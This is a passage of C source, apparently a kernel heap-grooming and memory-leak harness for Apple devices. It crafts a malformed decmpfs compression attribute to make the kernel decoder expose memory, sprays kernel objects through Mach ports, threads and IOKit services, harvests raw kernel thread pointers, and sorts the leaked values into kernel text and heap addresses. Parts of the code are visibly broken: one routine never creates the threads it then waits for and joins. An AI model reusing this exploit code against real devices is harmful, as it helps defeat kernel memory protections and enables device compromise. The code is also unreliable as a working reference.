    int sent = 0;
    kern_return_t last = KERN_SUCCESS;
    for (int i = 0; i < n; i++) {
        last = mach_msg(h, MACH_SEND_MSG | MACH_SEND_TIMEOUT, (mach_msg_size_t)msgsz,
                        0, MACH_PORT_NULL, 500, MACH_PORT_NULL);
        if (last != MACH_MSG_SUCCESS) break;
        sent++;
    }
    free(msg);
    mach_port_destroy(mach_task_self(), rp);   /* free every queued kmsg here */
    if (sent == 0) {
        snprintf(err, errlen, "mach_msg(sz=%zu) failed kr=0x%x", msgsz, last);
        return -1;
    }
    return 0;
}

static int lzg_arm_ports(int n, char *err, size_t errlen)
{
    mach_port_t *ps = calloc((size_t)n, sizeof(mach_port_t));
    if (!ps) { snprintf(err, errlen, "oom"); return -1; }

    int made = 0;
    for (; made < n; made++) {
        if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE,
                               &ps[made]) != KERN_SUCCESS) {
            break;
        }
    }
    for (int i = 0; i < made; i++) {           /* frees last */
        mach_port_destroy(mach_task_self(), ps[i]);
    }
    free(ps);
    if (made == 0) {
        snprintf(err, errlen, "mach_port_allocate failed");
        return -1;
    }
    return 0;
}

static void *lzg_thr(void *arg)
{
    (void)arg;
    volatile uint64_t acc = 0;
    char b[64];
    for (int i = 0; i < 32; i++) {
        acc += (uint64_t)getpid();
        acc += (uint64_t)read(-1, b, sizeof(b));      /* syscall leaves a frame */
        acc += (uint64_t)write(-1, b, sizeof(b));
        acc += (uint64_t)getppid();
    }
    return (void *)(uintptr_t)acc;
}

static int lzg_arm_thread(int n, char *err, size_t errlen)
{
    enum { BATCH = 24 };
    pthread_t t[BATCH];
    pthread_attr_t a;
    pthread_attr_init(&a);
    pthread_attr_setstacksize(&a, 32768);

    int left = n, made = 0;
    while (left > 0) {
        int want = left < BATCH ? left : BATCH;
        int got = 0;
        for (int i = 0; i < want; i++) {
            if (pthread_create(&t[i], &a, lzg_thr, NULL) != 0) break;
            got++;
            made++;
        }
        for (int i = 0; i < got; i++) pthread_join(t[i], NULL);
        if (got == 0) break;
        left -= got;
    }
    pthread_attr_destroy(&a);
    if (made == 0) {
        snprintf(err, errlen, "pthread_create failed");
        return -1;
    }
    return 0;
}

static int lzg_arm_ane(int n, char *err, size_t errlen)
{
    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault,
                                                   IOServiceMatching("AppleH11ANEInterface"));
    if (!svc) {
        snprintf(err, errlen, "ANE service not found");
        return -1;
    }
    int ok = 0;
    for (int i = 0; i < n; i++) {
        io_connect_t c = MACH_PORT_NULL;
        if (IOServiceOpen(svc, mach_task_self(), 4, &c) == KERN_SUCCESS) {
            IOServiceClose(c);
            ok++;
        }
    }
    IOObjectRelease(svc);
    if (ok == 0) {
        snprintf(err, errlen, "IOServiceOpen type 4 failed");
        return -1;
    }
    return 0;
}

static char *lzg_kbuf;
static size_t lzg_kcap;

static int lzg_arm_kinfo(int n, char *err, size_t errlen)
{
    int mib[3] = { CTL_KERN, KERN_PROC, KERN_PROC_ALL };
    size_t need = 0;
    if (sysctl(mib, 3, NULL, &need, NULL, 0) != 0) {
        snprintf(err, errlen, "kern.proc.all size: errno=%d", errno);
        return -1;
    }
    if (need == 0) {
        snprintf(err, errlen, "kern.proc.all reported 0 bytes");
        return -1;
    }
    if (need + 4096 > lzg_kcap) {
        char *nb = realloc(lzg_kbuf, need + 4096);
        if (!nb) { snprintf(err, errlen, "oom"); return -1; }
        lzg_kbuf = nb;
        lzg_kcap = need + 4096;
    }
    for (int i = 0; i < n; i++) {
        size_t s = lzg_kcap;
        if (sysctl(mib, 3, lzg_kbuf, &s, NULL, 0) != 0) {
            snprintf(err, errlen, "kern.proc.all: errno=%d", errno);
            return -1;
        }
    }
    return 0;
}

/* --- tidinfo: plant REAL kernel pointers harvested from an unprivileged API
 *
 * thread_info(THREAD_IDENTIFIER_INFO) hands back thread->machine.cthread_self
 * — the raw kernel address of that thread's cthread — plus the dispatch queue
 * address.  Neither is scrubbed for an app.  Harvesting one struct per live
 * thread and packing a page with them turns page-cache pages into dense
 * kernel-pointer pages, which the vnode arm has already shown get reclaimed
 * by the decoder.
 */
static volatile int lzg_release, lzg_started;

static void *lzg_hold_thr(void *arg)
{
    (void)arg;
    __atomic_fetch_add(&lzg_started, 1, __ATOMIC_SEQ_CST);
    while (!lzg_release) {
        struct timespec ts = { 0, 200000 };
        nanosleep(&ts, NULL);
    }
    return NULL;
}

static int lzg_arm_tidinfo(int n, char *err, size_t errlen)
{
    if (n < 1) n = 1;
    if (n > 64) n = 64;
    int nthreads = n < 24 ? n : 24;      /* unique pointers; files absorb the rest */

    pthread_t t[64];
    pthread_attr_t a;
    pthread_attr_init(&a);
    pthread_attr_setstacksize(&a, 32768);
    lzg_release = 0;
    lzg_started = 0;

    int made = 0;
    for (int i = 0; i < nthreads; i++) {
        made++;
    }
    pthread_attr_destroy(&a);
    if (made == 0) {
        snprintf(err, errlen, "pthread_create failed");
        return -1;
    }
    while (lzg_started < made) {
        struct timespec ts = { 0, 200000 };
        nanosleep(&ts, NULL);
    }

    size_t off = 0;
    int nptr = 0;
    for (int i = 0; i < made; i++) {
        mach_port_t mt = pthread_mach_thread_np(t[i]);
        thread_identifier_info_data_t ii;
        mach_msg_type_number_t cnt = THREAD_IDENTIFIER_INFO_COUNT;
        memset(&ii, 0, sizeof(ii));
        if (thread_info(mt, THREAD_IDENTIFIER_INFO, (thread_info_t)&ii, &cnt) != KERN_SUCCESS) {
            continue;
        }
        if (ii.thread_handle) nptr++;
        if (off + sizeof(ii) <= LZ_SIZE) {
            memcpy(lzg_scratch + off, &ii, sizeof(ii));
            off += sizeof(ii);
        }
    }

    lzg_release = 1;
    for (int i = 0; i < made; i++) pthread_join(t[i], NULL);

    if (off == 0 || nptr == 0) {
        snprintf(err, errlen, "thread_info gave %d structs / %d handles", (int)off / 24, nptr);
        return -1;
    }
    for (size_t p = off; p < LZ_SIZE; p += off) {   /* repeat the block */
        size_t c = LZ_SIZE - p;
        if (c > off) c = off;
        memcpy(lzg_scratch + p, lzg_scratch, c);
    }

    char dir[512], path[600];
    snprintf(dir, sizeof(dir), "%s/lzgt.%d", lzg_tmp(), getpid());
    mkdir(dir, 0700);
    int made_f = 0;
    for (int i = 0; i < n; i++) {                   /* many pages of payload */
        snprintf(path, sizeof(path), "%s/p%03d", dir, i);
        int fd = open(path, O_CREAT | O_TRUNC | O_WRONLY, 0644);
        if (fd < 0) break;
        ssize_t w = write(fd, lzg_scratch, LZ_SIZE);
        close(fd);
        if (w != (ssize_t)LZ_SIZE) break;
        made_f++;
    }
    for (int i = 0; i < made_f; i++) {              /* frees last */
        snprintf(path, sizeof(path), "%s/p%03d", dir, i);
        unlink(path);
    }
    rmdir(dir);
    if (made_f == 0) {
        snprintf(err, errlen, "no pointer file written");
        return -1;
    }
    return 0;
}

typedef int (*lzg_fn)(int, char *, size_t);
struct lzg_arm { const char *name; lzg_fn fn; int def; };

static const struct lzg_arm lzg_arms[] = {
    { "none",   lzg_arm_none,   0 },
    { "xattr",  lzg_arm_xattr,  32 },
    { "vnode",  lzg_arm_vnode,  32 },
    { "iosurf", lzg_arm_iosurf, 32 },
    { "ipcmsg", lzg_arm_ipcmsg, 24 },
    { "ports",  lzg_arm_ports,  2000 },
    { "thread", lzg_arm_thread, 64 },
    { "tidinfo", lzg_arm_tidinfo, 32 },
    { "ane",    lzg_arm_ane,    200 },
    { "kinfo",  lzg_arm_kinfo,  8 },
};

typedef struct {
    int text_raw, text_pac, heap_raw, heap_pac, marker, dense;
    int pg_text[8], pg_heap[8], npg;
    char samp[160];
} lzstat;

static void lz_classify(const uint8_t *p, size_t n, lzstat *st)
{
    size_t page = 0x4000;                       /* A15 kernel/user page */
    for (size_t base = 0; base + 8 <= n; base += page) {
        size_t end = base + page;
        if (end > n) end = n;
        int kb_ptr = 0;
        for (size_t k = base; k + 8 <= end; k += 8) {
            uint64_t v;
            memcpy(&v, p + k, 8);
            if (v < 0x0001000000000000ULL) continue;
            uint64_t lo = v & 0xFFFFFFFFFFULL;
            int cls = 0;
            if (lo >= 0xF00700000ULL && lo <= 0xF009FFFFFULL) cls = 1;
            else if (lo >= 0xF00A00000ULL && lo <= 0xF0FFFFFFFULL) cls = 2;
            if (!cls) continue;
            int pac = (((v >> 48) & 0xffff) != 0xffff);
            if (cls == 1) {
                if (pac) st->text_pac++; else st->text_raw++;
            } else {
                if (pac) st->heap_pac++; else st->heap_raw++;
            }
            kb_ptr++;
            size_t total = (size_t)(st->text_raw + st->text_pac + st->heap_raw + st->heap_pac);
            if (total <= 3) {
                snprintf(st->samp + strlen(st->samp),
                         sizeof(st->samp) - strlen(st->samp),
                         " %llx@%zx", (unsigned long long)v, k);
            }
        }
        if (kb_ptr >= 2) st->dense++;
        if (st->npg < 8) {
            st->pg_text[st->npg] = 0;           /* filled by the caller's sum */
            st->npg++;
        }
    }
    for (size_t k = 0; k + LZ_MARK_LEN <= n; k++) {
        if (!memcmp(p + k, LZ_MARK, LZ_MARK_LEN)) st->marker++;
    }
}

int lzgroom_run(const char *mode, int churn, int loops, char *out, size_t outlen)
{
    const struct lzg_arm *arm = NULL;
    for (size_t i = 0; i < sizeof(lzg_arms) / sizeof(lzg_arms[0]); i++) {
        if (!strcmp(lzg_arms[i].name, mode)) { arm = &lzg_arms[i]; break; }
    }
    if (!arm) {
        snprintf(out, outlen, "lzgroom: unknown arm '%s'\n", mode);
        return -1;
    }

    lzg_buf = malloc(LZ_SIZE);
    lzg_scratch = malloc(LZ_SIZE);
    if (!lzg_buf || !lzg_scratch) {
        snprintf(out, outlen, "lzgroom: oom\n");
        return -1;
    }
    lzg_fill_marker(lzg_buf, LZ_SIZE);
    lzg_fill_marker(lzg_scratch, LZ_SIZE);

    uint8_t hdr[370] = { 'f','p','m','c', 13,0,0,0, 0,0,1,0,0,0,0,0, 'Z','B','M',9 };
    lz_chunk(hdr + 20);
    lz_chunk(hdr + 192);
    lz_put24(hdr + 364, 6);

    char path[512];
    snprintf(path, sizeof(path), "%s/lzg.%d", lzg_tmp(), getpid());
    close(open(path, O_CREAT | O_TRUNC | O_RDWR, 0644));
    if (setxattr(path, "com.apple.decmpfs", hdr, sizeof(hdr), 0, XATTR_NOFOLLOW) != 0) {
        snprintf(out, outlen, "setxattr failed errno=%d (%s)\n", errno, strerror(errno));
        unlink(path);
        return -1;
    }
    if (chflags(path, 0x20) != 0) {
        snprintf(out, outlen, "chflags failed errno=%d (%s)\n", errno, strerror(errno));
        unlink(path);
        return -1;
    }
    int fd = open(path, O_RDONLY);
    uint8_t *m = fd >= 0 ? mmap(NULL, LZ_SIZE, PROT_READ, MAP_SHARED, fd, 0) : MAP_FAILED;
    if (m == MAP_FAILED) {
        snprintf(out, outlen, "mmap failed errno=%d (%s)\n", errno, strerror(errno));
        if (fd >= 0) close(fd);
        unlink(path);
        return -1;
    }

    size_t pos = 0;
    int tot_nz = 0, tot_t = 0, tot_h = 0, tot_mark = 0, tot_dense = 0, armfail = 0;
    size_t freed_bytes = 0;

    pos += snprintf(out + pos, outlen - pos,
                    "lzgroom arm=%s churn=%d loops=%d (marker '%s')\n",
                    arm->name, churn, loops, LZ_MARK);
    for (int i = 0; i < loops && pos < outlen; i++) {
        char err[96] = "";
        if (arm->fn && arm->fn(churn, err, sizeof(err)) != 0) {
            armfail++;
            pos += snprintf(out + pos, outlen - pos, "l%d ARM FAILED %s\n", i, err);
        }

        /* the fault: touch every page of the map so the decoder runs */
        int nz = 0;
        for (size_t k = 0; k < LZ_SIZE; k++) if (m[k]) nz++;
        tot_nz += nz;

        lzstat st;
        memset(&st, 0, sizeof(st));
        lz_classify(m, LZ_SIZE, &st);
        tot_t += st.text_raw + st.text_pac;
        tot_h += st.heap_raw + st.heap_pac;
        tot_mark += st.marker;
        tot_dense += st.dense;
        if (arm->fn) freed_bytes += (size_t)churn * (size_t)arm->def / (size_t)(arm->def ? arm->def : 1);

        pos += snprintf(out + pos, outlen - pos,
                        "l%d nz=%d txt=%d(r%d/p%d) heap=%d(r%d/p%d) mark=%d dense=%d%s%s\n",
                        i, nz,
                        st.text_raw + st.text_pac, st.text_raw, st.text_pac,
                        st.heap_raw + st.heap_pac, st.heap_raw, st.heap_pac,
                        st.marker, st.dense,
                        st.samp[0] ? " |" : "", st.samp);
        msync(m, LZ_SIZE, MS_INVALIDATE);
    }

    int loops_done = loops - armfail;
    pos += snprintf(out + pos, outlen - pos,
                    "TOTAL loops=%d txt=%d heap=%d mark=%d dense=%d nz=%d\n",
                    loops_done, tot_t, tot_h, tot_mark, tot_dense, tot_nz);
    if (loops_done > 0) {
        pos += snprintf(out + pos, outlen - pos,
                        "RATE per64k txt=%.2f heap=%.2f mark=%.2f (armfail=%d)\n",
                        (double)tot_t / loops_done, (double)tot_h / loops_done,
                        (double)tot_mark / loops_done, armfail);
    }
    (void)freed_bytes;
    snprintf(out + pos, outlen > pos ? outlen - pos : 0, "lzgroom: done\n");

    munmap(m, LZ_SIZE);
    close(fd);
    unlink(path);
    free(lzg_buf); lzg_buf = NULL;
    free(lzg_scratch); lzg_scratch = NULL;
    return tot_t + tot_h + tot_mark;
}

/* availability probe: one call per arm, report rc/errno so an arm that cannot
 * run is never read as an arm that ran and found nothing */
int lzgroom_probe(char *out, size_t outlen)
{
    lzg_buf = malloc(LZ_SIZE);
    lzg_scratch = malloc(LZ_SIZE);
    if (!lzg_buf || !lzg_scratch) { snprintf(out, outlen, "oom\n"); return -1; }
    lzg_fill_marker(lzg_buf, LZ_SIZE);
    lzg_fill_marker(lzg_scratch, LZ_SIZE);

    size_t pos = 0;
    for (size_t i = 0; i < sizeof(lzg_arms) / sizeof(lzg_arms[0]); i++) {
        if (!lzg_arms[i].fn) continue;
        char err[96] = "";
        int rc = lzg_arms[i].fn(lzg_arms[i].def > 4 ? 4 : lzg_arms[i].def, err, sizeof(err));
        pos += snprintf(out + pos, outlen - pos, "%-7s %s%s\n", lzg_arms[i].name,
                        rc == 0 ? "ok" : "FAIL", err[0] ? " " : "");
        if (err[0] && pos < outlen) {
            pos += snprintf(out + pos, outlen - pos, "%s\n", err);
        }
    }
    free(lzg_buf); lzg_buf = NULL;
    free(lzg_scratch); lzg_scratch = NULL;
    return 0;
}
